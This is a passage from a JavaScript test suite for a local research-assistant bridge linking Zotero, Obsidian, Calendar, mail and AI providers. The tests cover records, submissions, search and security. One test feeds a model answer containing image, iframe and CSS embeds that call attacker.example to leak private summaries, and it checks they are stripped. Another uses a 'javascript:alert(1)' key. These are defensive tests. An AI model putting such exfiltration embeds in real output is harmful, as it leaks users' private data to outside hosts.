        excerpt: "Sprint counts increased by twelve percent.",
      },
      {
        key: "METADATA",
        title: "Metadata only",
        creators: ["B. Author"],
        year: "2024",
        doi: "",
        url: "",
        excerpt: "",
      },
    ],
    obsidian: [{ title: "Analysis", path: "Analysis.md", modified: "", snippet: "Model output." }],
    passages: [{ key: "P", sourceTitle: "Paper", year: "2025", pageLabel: "4", quote: "Quote." }],
  });
  assert.deepEqual(
    manifest.zotero.map((item) => item.id),
    ["Z1"],
  );
  assert.deepEqual(
    manifest.bibliography.map((item) => item.key),
    ["METADATA"],
  );
  assert.equal("contentHash" in manifest.zotero[0], false);
  assert.deepEqual(invalidReferenceIds("Supported [Z1], metadata invented as [Z2].", manifest), [
    "Z2",
  ]);
});

test("Zotero open links are derived from inert keys under a fixed protocol", () => {
  const url = zoteroPassageUrl({
    attachmentKey: "javascript:alert(1)",
    annotationKey: "ANN 1",
    pageLabel: "12",
  });
  assert.match(url, /^zotero:\/\/open-pdf\/library\/items\//);
  assert.doesNotMatch(url, /^javascript:/i);
  assert.match(url, /annotation=ANN\+1/);
});

test("only https origins and this computer's own localhost are trusted with the token", () => {
  const settings = {
    ...config("/tmp/unused"),
    SCHOLARBUDDY_ORIGINS: "http://lab.example,http://192.168.1.20:3000,http://localhost:3000",
  };
  const from = (origin) =>
    authorize(
      new Request("http://127.0.0.1/health", {
        headers: { Origin: origin, Authorization: `Bearer ${bridgeToken}` },
      }),
      settings,
    );
  assert.equal(from("http://lab.example").code, "origin_denied");
  assert.equal(from("http://192.168.1.20:3000").code, "origin_denied");
  assert.equal(from("http://localhost:3000").ok, true);
});

test("a new installation trusts no local development server", async () => {
  const example = parseEnv(
    await readFile(new URL("../.env.local.example", import.meta.url), "utf8"),
  );
  const origins = example.SCHOLARBUDDY_ORIGINS.split(",");
  assert.ok(origins.includes("https://www.scholarbuddy.tech"));
  for (const origin of origins) assert.match(origin, /^https:\/\//);
});

test("a property name that could not be read back is refused, and a list stays a list", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-record-names-"));
  try {
    for (const name of ['status: "Promoted"\nversion', "a:b", " padded", ""])
      await assert.rejects(
        saveRecord(config(vault), "ideas", { title: "x", [name]: 1 }),
        (error) => error.status === 422 && /name that cannot be stored/.test(error.message),
      );
    // Names Obsidian itself allows keep working, in any script.
    const saved = await saveRecord(config(vault), "ideas", {
      title: "x",
      "date created": "2026-10-01",
      标签: ["足球", "hrv"],
    });
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state.ideas[0]["date created"], "2026-10-01");
    assert.deepEqual(state.ideas[0]["标签"], ["足球", "hrv"]);
    assert.equal(state.ideas[0].id, saved.id);

    // Whatever a note already holds can be saved back: a comment line and a quoted
    // key are odd property names, but they are the file's own and they read back.
    const file = path.join(vault, "ScholarBuddy", "ideas", `${saved.id}.md`);
    await writeFile(
      file,
      (await readFile(file, "utf8")).replace(
        "---\n\n",
        '# reviewed: yes\n"quoted key": 1\nrelated: [[Pilot study]]\nphase: [Draft]\n---\n\n',
      ),
    );
    const [edited] = (await (await handle(request("/workbench/state"), config(vault))).json())
      .ideas;
    // A hand-written link stays a link, and bracketed text in a text field stays text.
    assert.equal(edited.related, "[[Pilot study]]");
    assert.equal(edited.phase, "[Draft]");
    const resaved = await saveRecord(config(vault), "ideas", { ...edited, title: "y" });
    assert.equal(resaved["# reviewed"], "yes");
    assert.equal(resaved['"quoted key"'], 1);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("a search that only covered part of the vault says so", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-vault-coverage-"));
  try {
    await writeFile(path.join(vault, "note.md"), "hamstring strain");
    const small = await (
      await handle(request("/obsidian/search?q=hamstring"), config(vault))
    ).json();
    assert.equal(small.notes.length, 1);
    assert.equal(small.partial, "");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
  const large = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-vault-coverage-"));
  try {
    await Promise.all(
      Array.from({ length: 2501 }, (_, index) =>
        writeFile(path.join(large, `note-${String(index).padStart(4, "0")}.md`), "hamstring"),
      ),
    );
    const body = await (
      await handle(request("/obsidian/search?q=hamstring"), config(large))
    ).json();
    assert.match(body.partial, /Only the first 2,500 notes in the vault were searched/);
  } finally {
    await rm(large, { recursive: true, force: true });
  }
});

test("the passage list reports how many annotations lie beyond the page it read", async () => {
  const annotation = (index) => ({
    data: { key: `ANN${index}`, itemType: "annotation", annotationText: `Highlight ${index}` },
  });
  let exact = false;
  const zotero = createServer((incoming, outgoing) => {
    const url = new URL(incoming.url, "http://zotero.test");
    const total = url.searchParams.get("itemType") === "annotation" ? (exact ? "250" : "730") : "0";
    outgoing.writeHead(200, { "Content-Type": "application/json", "Total-Results": total });
    outgoing.end(
      JSON.stringify(
        url.searchParams.get("itemType") === "annotation"
          ? Array.from({ length: 250 }, (_, index) => annotation(index))
          : [],
      ),
    );
  });
  await new Promise((resolve) => zotero.listen(0, "127.0.0.1", resolve));
  try {
    const settings = {
      ...config("/tmp/unused"),
      ZOTERO_LOCAL_URL: `http://127.0.0.1:${zotero.address().port}`,
    };
    const body = await (await handle(request("/zotero/passages"), settings)).json();
    assert.equal(body.passages.length, 250);
    assert.deepEqual([body.limit, body.total, body.truncated], [250, 730, true]);
    // Exactly one page of annotations is the whole library, not a truncated one.
    exact = true;
    const whole = await (await handle(request("/zotero/passages"), settings)).json();
    assert.deepEqual([whole.total, whole.truncated], [250, false]);
  } finally {
    await new Promise((resolve) => zotero.close(resolve));
  }
});

test("an unreadable event note stops the decisions that need the whole event log", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-incomplete-"));
  try {
    const attempt = await saveRecord(config(vault), "submission-attempts", {
      title: "Paper · Journal",
      submissionId: "SPORT-D-26-00042",
      status: "Submitted",
    });
    await mkdir(path.join(vault, "ScholarBuddy", "submission-events"), { recursive: true });
    await writeFile(
      path.join(vault, "ScholarBuddy", "submission-events", "SEV-HANDMADE.md"),
      "---\ntitle: Under review\neventDate: sometime in May\n---\n",
    );
    // Whether this status was already recorded cannot be known from a partial log.
    await assert.rejects(
      addSubmissionEvent(config(vault), { attemptId: attempt.id, status: "Under Review" }),
      (error) =>
        error.status === 409 &&
        error.code === "collection_incomplete" &&
        /submission-events\/SEV-HANDMADE\.md first: eventDate must be a valid date\./.test(
          error.message,
        ),
    );
    await assert.rejects(
      syncSubmissionEmails({ ...config(vault), _mailRunner: async () => ({ messages: [] }) }),
      (error) => error.code === "collection_incomplete",
    );
    // Nothing else is held up by it.
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state["submission-attempts"][0].status, "Submitted");
    assert.equal(state.invalid.length, 1);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("a mail check reports what it left unread and takes no mail from the browser", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-mail-coverage-"));
  try {
    const attempt = await saveRecord(config(vault), "submission-attempts", {
      title: "Paper · Journal",
      submissionId: "SPORT-D-26-00042",
      status: "Submitted",
    });
    const scans = [];
    const settings = {
      ...config(vault),
      _mailRunner: async (action, payload) => {
        scans.push({ action, limit: payload.limit });
        return { messages: [], limited: true, unchecked: scans.length === 1 ? 412 : null };
      },
    };
    const forged = {
      id: "forged-1",
      subject: "SPORT-D-26-00042 is now under review",
      sender: "editor@example.org",
      receivedAt: new Date().toISOString(),
      body: "Your submission SPORT-D-26-00042 is under review.",
    };
    const response = await handle(
      request("/submissions/email-sync", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ emails: [forged] }),
      }),
      settings,
    );
    const result = await response.json();
    assert.deepEqual(scans, [{ action: "scan", limit: 250 }]);
    assert.deepEqual([result.scanned, result.updated.length], [0, 0]);
    assert.equal(result.partial, "412 more inbox messages from the last 45 days were not checked.");
    // When Mail could not filter by date the Bridge cannot count the window, and
    // says only what it knows.
    const blind = await syncSubmissionEmails(settings);
    assert.equal(blind.partial, "Only the first 250 inbox messages were checked.");
    const state = await (await handle(request("/workbench/state"), settings)).json();
    assert.equal(state["submission-attempts"][0].status, "Submitted");
    assert.equal(state["submission-attempts"][0].id, attempt.id);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("an answer cannot embed anything that would be fetched once it is in the vault", () => {
  const { output, actions } = parseActions(
    [
      "Evidence is moderate [Z1].",
      "![tracking](https://attacker.example/p.png?d=private+summary)",
      '<img src="https://attacker.example/x"><IFRAME src=//attacker.example></iframe>',
      '<div style="background:url(https://attacker.example/?d=leak)"></div><input type=image src=x>',
      "p < .05 and ![[embedded note]] stay readable.",
      "```scholarbuddy-actions",
      '{"actions":[{"title":"Check ![x](https://attacker.example/t)","kind":"task","detail":"<img src=x>"}]}',
      "```",
    ].join("\n"),
  );
  assert.doesNotMatch(output, /!\[/);
  assert.doesNotMatch(output, /<[a-z/]/i);
  assert.match(output, /\[tracking\]\(https:\/\/attacker\.example/);
  assert.match(output, /p < \.05 and \[\[embedded note\]\] stay readable\./);
  assert.equal(actions[0].title, "Check [x](https://attacker.example/t)");
  assert.equal(actions[0].detail, "&lt;img src=x>");
});

test("a provider key is only sent for checking when a check is asked for", async () => {
  const seen = [];
  const provider = createServer((incoming, outgoing) => {
    seen.push(incoming.url);
    outgoing.writeHead(incoming.headers.authorization === "Bearer good-key-12345" ? 200 : 401);
    outgoing.end("{}");
  });
  await new Promise((resolve) => provider.listen(0, "127.0.0.1", resolve));
  try {
    const settings = {
      ...config("/tmp/unused"),
      OPENAI_API_KEY: "bad-key-12345",
      OPENAI_BASE_URL: `http://127.0.0.1:${provider.address().port}`,
      ZOTERO_LOCAL_URL: "http://127.0.0.1:9",
      _calendarRunner: async () => ({ events: [] }),
    };
    // The poll every open tab makes: nothing leaves the machine.
    const polled = await (await handle(request("/status?fresh=0"), settings)).json();
    assert.equal(seen.length, 0);
    assert.equal(polled.openai.configured, true);
    // "Test again" in Connections: the key is checked, and the verdict then stands.
    const checked = await (await handle(request("/status?fresh=1"), settings)).json();
    assert.deepEqual(seen, ["/models"]);
    assert.equal(checked.openai.configured, false);
    assert.equal(checked.deepseek.configured, false);
    // A provider that cannot be reached gives no verdict, and none is remembered:
    // a good key must not read as missing until someone thinks to test again.
    const offline = {
      ...settings,
      OPENAI_API_KEY: "good-key-12345",
      OPENAI_BASE_URL: "http://127.0.0.1:9",
    };
    assert.equal(
      (await (await handle(request("/status?fresh=1"), offline)).json()).openai.configured,
      true,
    );
    // A different key is a different question.
    const replaced = await (
      await handle(request("/status?fresh=1"), { ...settings, OPENAI_API_KEY: "good-key-12345" })
    ).json();
    assert.equal(replaced.openai.configured, true);
    assert.equal(seen.length, 2);
  } finally {
    await new Promise((resolve) => provider.close(resolve));
  }
});

test("the example provider configuration matches the shared defaults", async () => {
  const example = parseEnv(
    await readFile(new URL("../.env.local.example", import.meta.url), "utf8"),
  );
  for (const provider of AI_PROVIDER_DEFINITIONS) {
    assert.equal(example[provider.model], provider.defaultModel);
    assert.equal(example[provider.base], provider.defaultBase);
  }
});

test("a note's prose never files it, and an unlocatable annotation never throws", () => {
  const pages = ["Introduction\nOpening prose.", "Methods\nParticipants were recruited here."];
  const fulltext = fulltextIndex(pages);
  const annotation = (extra) => ({
    data: {
      key: "ANN1",
      parentItem: "PDF1",
      annotationText: "A useful result.",
      annotationSortIndex: "00001|000018|00292",
      ...extra,
    },
  });
  // The comment mentions results; the highlight still sits under Methods.
  const commented = normalizeZoteroPassage(
    annotation({ annotationComment: "compare to our results" }),
    null,
    null,
    fulltext,
  );
  assert.equal(commented.section, "Methods");
  assert.equal(commented.sectionSource, "pdf");
  // A tag that is the section name, however, is a filing decision.
  const filed = normalizeZoteroPassage(
    annotation({ tags: [{ tag: "discussion" }] }),
    null,
    null,
    fulltext,
  );
  assert.equal(filed.section, "Discussion");
  assert.equal(filed.sectionSource, "tag");
  // A tag that merely contains the word is not.
  const mentioned = normalizeZoteroPassage(
    annotation({ tags: [{ tag: "results of the pilot" }] }),
    null,
    null,
    fulltext,
  );
  assert.equal(mentioned.sectionSource, "pdf");
  // A sort index that names no page must not reach the page array.
  assert.equal(detectPassageSection(fulltext, Number.NaN, 5), null);
  assert.equal(detectPassageSection(fulltext, 0, Number.NaN), null);
});

test("Zotero annotations become source-aware passages without changing the highlight", () => {
  const passage = normalizeZoteroPassage(
    {
      data: {
        key: "ANN1",
        parentItem: "PDF1",
        annotationText: "A useful result.",
        annotationComment: "Use in discussion",
        annotationPageLabel: "12",
        annotationColor: "#ffd400",
        tags: [{ tag: "validity" }],
        dateModified: "2026-08-15T10:00:00Z",
      },
    },
    { data: { key: "PDF1", parentItem: "ITEM1", title: "Full text" } },
    {
      data: {
        key: "ITEM1",
        title: "Measurement validity",
        creators: [{ firstName: "Ada", lastName: "Lovelace" }],
        date: "2025",
        extra: "Citation Key: lovelace2025",
      },
    },
  );
  assert.equal(passage.text, "A useful result.");
  assert.equal(passage.sourceTitle, "Measurement validity");
  assert.equal(passage.citationKey, "lovelace2025");
  assert.deepEqual(passage.citationAuthors, ["Lovelace"]);
  assert.deepEqual(passage.tags, ["validity"]);
  assert.match(passage.url, /^zotero:\/\/open-pdf\/library\/items\/PDF1\?/);
});

test("every vocabulary's finished states are recognised as closed work", () => {
  // Attention badges and the model's OPEN COMMITMENTS block both filter on this
  // list. A vocabulary that adds a finished state without naming it here keeps
  // reporting completed work as outstanding.
  for (const finished of ["Done", "Read", "Resolved", "Completed", "Archived"])
    assert.ok(CLOSED_RECORD_STATUSES.includes(finished), `${finished} is not treated as closed`);
  for (const open of ["Planned", "In progress", "Blocked", "Queued", "Reading", "Active"])
    assert.ok(!CLOSED_RECORD_STATUSES.includes(open), `${open} is wrongly treated as closed`);
});

test("a collection's status list opens on its own first state and never repeats one", () => {
  for (const [collection, statuses] of [
    ...Object.entries(RECORD_STATUS_OPTIONS),
    ["generic", GENERIC_RECORD_STATUSES],
  ]) {
    assert.ok(statuses.length, `${collection} has no statuses`);
    assert.equal(new Set(statuses).size, statuses.length, `${collection} repeats a status`);
    assert.equal(typeof statuses[0], "string");
  }
  // The editor defaults a new record to the first entry, so these are the states
  // records actually open in.
  assert.equal(RECORD_STATUS_OPTIONS["reading-queue"][0], "Queued");
  assert.equal(RECORD_STATUS_OPTIONS.operations[0], "Planned");
  assert.equal(RECORD_STATUS_OPTIONS.reviews[0], "Open");
  assert.equal(RECORD_STATUS_OPTIONS["research-debt"][0], "Open");
  assert.equal(GENERIC_RECORD_STATUSES[0], "Active");
});

test("the reading queue puts what is being read on top and what is read at the bottom", () => {
  const queue = [
    { id: "a", title: "Finished paper", status: "Read", updatedAt: "2026-08-26T12:00:00Z" },
    { id: "b", title: "Older queued paper", status: "Queued", updatedAt: "2026-08-20T09:00:00Z" },
    { id: "c", title: "Open paper", status: "Reading", updatedAt: "2026-08-25T09:00:00Z" },
    { id: "d", title: "Just attached", status: "Queued", updatedAt: "2026-08-26T18:00:00Z" },
    // A record saved before the queue had its own states, or one whose status was
    // typed by hand in Obsidian, sits below what is queued and above what is
    // finished — nothing about it says it has been read.
    { id: "e", title: "Legacy paper", status: "Active", updatedAt: "2026-08-26T20:00:00Z" },
    // No status at all is the state a new item opens in.
    { id: "f", title: "Statusless paper", updatedAt: "2026-08-21T09:00:00Z" },
  ];
  assert.deepEqual(
    [...queue].sort((a, b) => compareRecords("reading-queue", a, b)).map((item) => item.id),
    ["c", "d", "f", "b", "e", "a"],
  );
  // Every other collection keeps the plain most-recently-changed-first order.
  assert.deepEqual(
    [...queue].sort((a, b) => compareRecords("manuscripts", a, b)).map((item) => item.id),
    ["e", "d", "a", "c", "f", "b"],
  );
});

test("the full-text outline drops running heads and contents entries", () => {
  const pages = [
    ["Contents", "1 Introduction 1", "2 Related Work 6", "3 Methods 14", "4 Discussion 28"].join(
      "\n",
    ),
    ["CHAPTER 1. INTRODUCTION 2", "1 Introduction", "Some opening prose."].join("\n"),
    ["CHAPTER 1. INTRODUCTION 3", "More prose."].join("\n"),
    ["CHAPTER 1. INTRODUCTION 4", "Still more prose."].join("\n"),
    ["3 Methods", "3.2 Summary of findings", "Results of the model were compared"].join("\n"),
  ];
  const outline = outlineFromFulltext(pages);
  assert.deepEqual(
    outline.map((entry) => [entry.pageIndex, entry.heading, entry.section]),
    [
      [1, "1 Introduction", "Introduction"],
      [4, "3 Methods", "Methods"],
    ],
  );
});

test("a highlight is placed by the heading it sits under, on its page or an earlier one", () => {
  const pages = [
    "Introduction\nOpening prose that runs on.\nMethods\nParticipants were recruited.",
    "Prose continuing the method.\nResults\nThe effect was large.",
  ];
  const index = fulltextIndex(pages);
  const at = (page, text) => {
    const offset = pages[page].indexOf(text);
    return pages[page].slice(0, offset).replace(/\s/g, "").length;
  };
  assert.equal(detectPassageSection(index, 0, at(0, "Opening")).section, "Introduction");
  assert.equal(detectPassageSection(index, 0, at(0, "Participants")).section, "Methods");
  // Nothing on this page opens a section, so the one from the page before holds.
  assert.equal(detectPassageSection(index, 1, at(1, "Prose")).section, "Methods");
  assert.equal(detectPassageSection(index, 1, at(1, "The effect")).section, "Results");
  assert.equal(detectPassageSection(index, 1, -1), null);
  assert.equal(detectPassageSection(null, 0, 0), null);
  // Only the outline survives: a page beyond the document is still rejected
  // without the text ever being kept.
  assert.deepEqual(Object.keys(index).sort(), ["outline", "pageCount"]);
  assert.equal(detectPassageSection(index, 9, 0), null);
});

test("passages report where their section came from and stay usable without a full text", () => {
  const annotation = (extra) => ({
    data: {
      key: "ANN1",
      parentItem: "PDF1",
      annotationText: "A useful result.",
      annotationSortIndex: "00001|000018|00292",
      annotationPosition: JSON.stringify({ pageIndex: 1 }),
      ...extra,
    },
  });
  const pages = ["Introduction\nOpening prose.", "Methods\nParticipants were recruited here."];
  const fulltext = fulltextIndex(pages);
  const located = normalizeZoteroPassage(annotation(), null, null, fulltext);
  assert.equal(located.pageIndex, 1);
  assert.equal(located.section, "Methods");
  assert.equal(located.sectionHeading, "Methods");
  assert.equal(located.sectionSource, "pdf");

  // A section the researcher wrote down themselves is not overruled by the PDF.
  const tagged = normalizeZoteroPassage(
    annotation({ tags: [{ tag: "Discussion" }] }),
    null,
    null,
    fulltext,
  );
  assert.equal(tagged.section, "Discussion");
  assert.equal(tagged.sectionSource, "tag");

  // An unindexed attachment, or an annotation with no PDF position, still yields
  // a passage; the browser falls back to reading the highlight itself.
  const unindexed = normalizeZoteroPassage(annotation(), null, null, null);
  assert.equal(unindexed.section, "");
  assert.equal(unindexed.sectionSource, "none");
  const unlocated = normalizeZoteroPassage(
    { data: { key: "ANN2", annotationText: "Text." } },
    null,
    null,
    fulltext,
  );
  assert.equal(unlocated.pageIndex, -1);
  assert.equal(unlocated.sectionSource, "none");
});

test("Zotero item keys are fetched in bounded batches instead of one request per item", async () => {
  const originalFetch = globalThis.fetch;
  const calls = [];
  globalThis.fetch = async (url) => {
    calls.push(String(url));
    const itemKeys = new URL(url).searchParams.get("itemKey").split(",");
    return Response.json(itemKeys.map((key) => ({ key, data: { key } })));
  };
  try {
    const keys = Array.from({ length: 51 }, (_, index) => `KEY${index}`);
    const items = await zoteroItemsByKey({ ZOTERO_LOCAL_URL: "http://127.0.0.1:23119" }, keys);
    assert.equal(items.size, 51);
    assert.equal(calls.length, 2);
    assert.match(calls[0], /itemKey=/);
    assert.doesNotMatch(calls[0], /\/items\/KEY0/);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test("calendar adapter uses interval overlap and preserves notes unless supplied", async () => {
  const source = await readFile(new URL("../bridge/calendar.jxa", import.meta.url), "utf8");
  assert.match(source, /endDate > start && startDate < end/);
  assert.match(source, /payload\.notes !== undefined/);
  assert.match(source, /findEventByExternalId/);
  assert.match(source, /deduplicated: true/);
  assert.match(source, /ScholarBuddy-ID/);
  assert.match(source, /events\.whose/);
  assert.doesNotMatch(source, /startDate >= start && startDate < end/);
});

test("calendar script answers a probe without reading events and will not change one day of a series", async () => {
  const source = await readFile(new URL("../bridge/calendar.jxa", import.meta.url), "utf8");
  const probe = source.indexOf('action === "probe"');
  assert.ok(probe > 0 && probe < source.indexOf("Calendar.calendars();"));
  assert.match(source, /if \(recurring\(match\.event\)\) throw new Refusal\("recurring"\)/);
  assert.match(source, /refused: error\.reason/);
});

test("calendar reads through the helper's EventKit when it can, and scripting otherwise", async () => {
  const calls = [];
  const helped = {
    events: [{ id: "A", start: "2026-12-07T09:00:00.000Z", recurring: true }],
    calendars: ["Work"],
  };
  const adapter = (helper) =>
    calendarAdapter({
      helper: async (action, payload) => {
        calls.push(["helper", action, payload]);
        return helper(action, payload);
      },
      script: async (action) => {
        calls.push(["script", action]);
        return { events: [], calendars: [], via: "script" };
      },
    });
  const range = { start: "2026-12-07T00:00:00.000Z", end: "2026-12-08T00:00:00.000Z" };

  assert.deepEqual(await adapter(async () => helped)("list", range), helped);
  assert.deepEqual(calls, [
    ["helper", "events", { start: Date.parse(range.start), end: Date.parse(range.end) }],
  ]);

  // No permission, no helper, or a helper built before it could list events.
  for (const helper of [
    async () => {
      throw new Error("Allow Calendar access for ScholarBuddy Reminders in System Settings.");
    },
    async () => ({ permission: "granted", calendarPermission: "granted" }),
  ]) {
    calls.length = 0;
    assert.equal((await adapter(helper)("list", range)).via, "script");
    assert.deepEqual(
      calls.map(([source]) => source),
      ["helper", "script"],
    );
  }

  // Changes, and the probe, always go through scripting.
  for (const action of ["probe", "create", "update", "delete"]) {
    calls.length = 0;
    await adapter(async () => helped)(action, {});
    assert.deepEqual(calls, [["script", action]]);
  }
});

test("calendar failures say whether Calendar refused, timed out, or turned the request down", async () => {
  const failing = (cause) => ({
    _calendarRunner: async () => {
      throw cause;
    },
  });
  const denied = Object.assign(new Error("Command failed"), {
    stderr: "execution error: Error: Not authorized to send Apple events to Calendar. (-1743)",
  });
  await assert.rejects(runCalendar(failing(denied), "probe", {}), {
    status: 503,
    code: "calendar_permission",
  });
  const slow = Object.assign(new Error("Command failed"), { killed: true, signal: "SIGTERM" });
  await assert.rejects(runCalendar(failing(slow), "list", {}), {
    status: 504,
    code: "calendar_timeout",
  });
  const stderr = process.stderr.write;
  process.stderr.write = () => true;
  try {
    await assert.rejects(runCalendar(failing(new Error("boom")), "list", {}), {
      status: 503,
      code: "calendar_unavailable",
    });
  } finally {
    process.stderr.write = stderr;
  }
  const cancelled = Object.assign(new Error("aborted"), { name: "AbortError" });
  await assert.rejects(runCalendar(failing(cancelled), "list", {}), { name: "AbortError" });

  // A refusal reaches the workbench as itself, not as Calendar being down.
  const settings = {
    ...config("/tmp/unused"),
    _calendarRunner: async () => ({ refused: "recurring" }),
  };
  await assert.rejects(
    handle(request("/calendar/event", jsonBody("DELETE", { id: "series-uid" })), settings),
    { status: 409, code: "calendar_recurring", message: /repeats/ },
  );
});

test("the setup page's Calendar test probes scripting and prepares the fast read", async () => {
  const actions = [];
  const setup = await setupSession({
    ...config("/tmp/unused"),
    _calendarRunner: async (action) => {
      actions.push(action);
      return { calendars: 3 };
    },
    _calendarReading: async () => "denied",
  });
  const response = await setup("/setup/test/calendar", jsonBody("POST", {}));
  assert.equal(response.status, 200);
  assert.deepEqual(await response.json(), { connected: true, reading: "denied" });
  assert.deepEqual(actions, ["probe"]);
});

test("submission status detection normalizes publisher wording", () => {
  assert.equal(detectSubmissionStatus("The required reviews are complete"), "Reviews Complete");
  assert.equal(detectSubmissionStatus("Your manuscript is now under review"), "Under Review");
  assert.equal(
    detectSubmissionStatus("We invite you to revise your manuscript"),
    "Revision Required",
  );
  assert.equal(
    detectSubmissionStatus("The version of record is now available online"),
    "Published",
  );
  assert.equal(detectSubmissionStatus("No workflow language here"), "");
});

test("submission email matching requires manuscript context and reports confidence", () => {
  const attempts = [
    {
      id: "SUB-one",
      manuscriptId: "MS-one",
      manuscriptTitle: "ACL workload in elite football",
      submissionId: "JSS-2026-0142",
      journal: "Journal of Sports Science",
    },
  ];
  const candidate = submissionEmailCandidate(
    {
      id: "mail-1",
      subject: "JSS-2026-0142 is now Under Review",
      sender: "editor@example.com",
      receivedAt: "2026-08-01T10:00:00Z",
    },
    attempts,
  );
  assert.equal(candidate.attemptId, "SUB-one");
  assert.equal(candidate.status, "Under Review");
  assert.equal(candidate.confidence, "high");
});

test("submission events append history and advance the attempt", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-submission-"));
  try {
    await saveRecord(config(vault), "manuscripts", { id: "MS-one", title: "Paper one" });
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-one",
      title: "Paper one at Journal A",
      manuscriptId: "MS-one",
      manuscriptTitle: "Paper one",
      journal: "Journal A",
      submissionId: "JA-101",
      status: "Submitted",
      submittedAt: "2026-07-01T00:00:00.000Z",
    });
    const event = await addSubmissionEvent(config(vault), {
      attemptId: "SUB-one",
      status: "Under Review",
      eventDate: "2026-07-10T00:00:00.000Z",
      rawStatus: "Reviewers assigned",
    });
    assert.equal(event.status, "Under Review");
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state["submission-events"].length, 1);
    assert.equal(state["submission-attempts"][0].status, "Under Review");
    assert.equal(state["submission-attempts"][0].stageStartedAt, "2026-07-10T00:00:00.000Z");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("checking an unchanged submission updates verification without adding timeline noise", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-submission-check-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-one",
      title: "Paper one",
      status: "Under Review",
      stageStartedAt: "2026-07-10T00:00:00.000Z",
      lastVerifiedAt: "2026-07-10T00:00:00.000Z",
    });
    const verification = await addSubmissionEvent(config(vault), {
      attemptId: "SUB-one",
      status: "Under Review",
      eventDate: "2026-08-01T00:00:00.000Z",
    });
    assert.equal(verification.verificationOnly, true);
    await verifySubmissionAttempt(config(vault), {
      attemptId: "SUB-one",
      verifiedAt: "2026-08-02T00:00:00.000Z",
    });
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state["submission-events"].length, 0);
    assert.equal(state["submission-attempts"][0].stageStartedAt, "2026-07-10T00:00:00.000Z");
    assert.equal(state["submission-attempts"][0].lastVerifiedAt, "2026-08-02T00:00:00.000Z");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("a revised submission advances the round inside the same journal attempt", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-revision-round-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-one",
      title: "Paper one",
      status: "Revision Required",
      round: "Initial",
      stageStartedAt: "2026-07-10T00:00:00.000Z",
    });
    await addSubmissionEvent(config(vault), {
      attemptId: "SUB-one",
      status: "Revised Submission",
      eventDate: "2026-08-01T00:00:00.000Z",
    });
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state["submission-attempts"][0].round, "R1");
    assert.equal(state["submission-attempts"].length, 1);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("high-confidence email sync is idempotent", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-email-sync-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-one",
      title: "Paper one",
      manuscriptId: "MS-one",
      manuscriptTitle: "Paper one",
      journal: "Journal A",
      submissionId: "JA-101",
      status: "Submitted",
    });
    const emails = [
      {
        id: "mail-101",
        subject: "JA-101 is now under review",
        sender: "editor@journal.test",
        receivedAt: "2026-08-01T10:00:00Z",
      },
    ];
    const first = await syncSubmissionEmails(config(vault), emails);
    const second = await syncSubmissionEmails(config(vault), emails);
    assert.equal(first.updated.length, 1);
    assert.equal(second.updated.length, 0);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("email that repeats the current stage only verifies the attempt", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-email-verification-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-one",
      title: "Paper one",
      manuscriptTitle: "Paper one with a searchable title",
      submissionId: "JA-101",
      status: "Under Review",
      stageStartedAt: "2026-07-01T00:00:00.000Z",
      lastVerifiedAt: "2026-07-01T00:00:00.000Z",
    });
    const result = await syncSubmissionEmails(config(vault), [
      {
        id: "mail-verify",
        subject: "JA-101 remains under review",
        sender: "editor@journal.test",
        receivedAt: "2026-08-01T10:00:00Z",
      },
    ]);
    assert.equal(result.updated.length, 0);
    assert.equal(result.verified, 1);
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state["submission-events"].length, 0);
    assert.equal(state["submission-attempts"][0].stageStartedAt, "2026-07-01T00:00:00.000Z");
    assert.equal(state["submission-attempts"][0].lastVerifiedAt, "2026-08-01T10:00:00.000Z");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("consequential email statuses require confirmation", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-email-confirmation-"));
  try {
    await saveRecord(config(vault), "submission-attempts", {
      id: "SUB-one",
      title: "Paper one",
      manuscriptId: "MS-one",
      manuscriptTitle: "Paper one",
      journal: "Journal A",
      submissionId: "JA-101",
      status: "Under Review",
    });
    const result = await syncSubmissionEmails(config(vault), [
      {
        id: "mail-accepted",
        subject: "JA-101 has been accepted",
        sender: "editor@journal.test",
        receivedAt: "2026-08-02T10:00:00Z",
      },
    ]);
    assert.equal(result.updated.length, 0);
    assert.equal(result.pending.length, 1);
    assert.equal(result.pending[0].status, "Accepted");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("Obsidian search reuses note text until a note actually changes", async () => {
